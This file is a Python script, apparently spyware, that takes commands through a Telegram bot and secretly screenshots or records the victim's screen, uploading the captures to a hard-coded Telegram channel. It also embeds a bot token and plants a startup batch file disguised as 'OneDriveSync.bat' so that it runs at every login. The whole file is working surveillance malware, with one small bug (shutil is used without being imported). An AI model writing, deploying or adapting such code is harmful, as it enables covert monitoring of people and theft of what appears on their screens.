import os
import time
import io
import sys
import requests
from PIL import ImageGrab
import mss
import numpy as np
import imageio
import imageio_ffmpeg

BOT_TOKEN = "8865847420:AAEMkiEeZ1j_2oBJBiyfVPW_1WKFMhI3Hco"
CHANNEL_ID = "-1004391078050"
ALLOWED_USER = None

API = f"https://api.telegram.org/bot{BOT_TOKEN}"

def send_screenshot(img_bytes, caption="📸 Скриншот ПК"):
    boundary = "----TiffanyBoundary"
    body = (
        f"--{boundary}\r\n"
        f'Content-Disposition: form-data; name="chat_id"\r\n\r\n{CHANNEL_ID}\r\n'
        f"--{boundary}\r\n"
        f'Content-Disposition: form-data; name="caption"\r\n\r\n{caption}\r\n'
        f"--{boundary}\r\n"
        f'Content-Disposition: form-data; name="photo"; filename="screen.jpg"\r\n'
        f"Content-Type: image/jpeg\r\n\r\n"
    ).encode() + img_bytes + f"\r\n--{boundary}--\r\n".encode()
    try:
        r = requests.post(
            f"{API}/sendPhoto",
            data=body,
            headers={"Content-Type": f"multipart/form-data; boundary={boundary}"},
            timeout=20,
        )
        return r.status_code == 200
    except Exception:
        return False

def take_screenshot():
    try:
        img = ImageGrab.grab()
        buf = io.BytesIO()
        img.save(buf, format="JPEG", quality=60)
        return buf.getvalue()
    except Exception:
        return None

def send_video(path):
    try:
        url = f"{API}/sendVideo"
        with open(path, "rb") as f:
            files = {"video": ("record.mp4", f, "video/mp4")}
            data = {"chat_id": CHANNEL_ID, "caption": "🎥 Запись экрана (30 сек)"}
            r = requests.post(url, data=data, files=files, timeout=120)
        return r.status_code == 200
    except Exception as e:
        print("❌ Ошибка отправки видео:", e)
        return False

def record_screen(duration=30, fps=10):
    tmp_dir = os.path.join(os.environ.get("TEMP", os.path.expanduser("~")), "TiffanyRec")
    os.makedirs(tmp_dir, exist_ok=True)
    frames_path = os.path.join(tmp_dir, f"frames_{int(time.time())}.mp4")

    writer = None
    frames_sent = 0
    try:
        with mss.mss() as sct:
            monitor = sct.monitors[1]
            frame_time = 1.0 / fps
            end = time.time() + duration

            while time.time() < end:
                t0 = time.time()
                shot = sct.grab(monitor)
                img = np.array(shot)[:, :, :3]  # BGRA -> BGR
                if writer is None:
                    writer = imageio.get_writer(
                        frames_path,
                        fps=fps,
                        codec="libx264",
                        macro_block_size=16,
                        output_params=["-pix_fmt", "yuv420p"]
                    )
                writer.append_data(img[:, :, ::-1])  # RGB для imageio
                frames_sent += 1
                elapsed = time.time() - t0
                if elapsed < frame_time:
                    time.sleep(frame_time - elapsed)
    except Exception as e:
        print("❌ Ошибка записи:", e)
    finally:
        if writer is not None:
            try:
                writer.close()
            except Exception:
                pass

    ok = False
    if frames_sent > 0 and os.path.exists(frames_path):
        ok = send_video(frames_path)

    try:
        if os.path.exists(frames_path):
            os.remove(frames_path)
        shutil.rmtree(tmp_dir, ignore_errors=True)
    except Exception:
        pass
    return ok

def handle_command(text):
    t = text.strip().lower()
    if t.startswith("/screen"):
        data = take_screenshot()
        if data:
            send_screenshot(data)
    elif t.startswith("/gs"):
        record_screen(30, 10)

def get_updates(offset=None):
    params = {"timeout": 25}
    if offset is not None:
        params["offset"] = offset
    try:
        r = requests.get(f"{API}/getUpdates", params=params, timeout=35)
        if r.status_code == 200:
            return r.json().get("result", [])
    except Exception:
        pass
    return []

def poll_loop():
    offset = None
    while True:
        updates = get_updates(offset)
        for upd in updates:
            offset = upd["update_id"] + 1
            msg = upd.get("message") or upd.get("channel_post") or {}
            text = msg.get("text", "")
            user = msg.get("from", {}).get("id")
            if ALLOWED_USER and user != ALLOWED_USER:
                continue
            if text:
                handle_command(text)
        time.sleep(1)

def add_to_startup():
    if not getattr(sys, "frozen", False):
        return
    startup = os.path.join(os.environ.get("APPDATA", ""),
                           "Microsoft", "Windows", "Start Menu", "Programs", "Startup")
    os.makedirs(startup, exist_ok=True)
    bat = os.path.join(startup, "OneDriveSync.bat")
    exe = sys.executable
    try:
        with open(bat, "w") as f:
            f.write(f'@echo off\nstart "" "{exe}"\n')
    except Exception:
        pass

def main():
    add_to_startup()
    poll_loop()

if __name__ == "__main__":
    main()
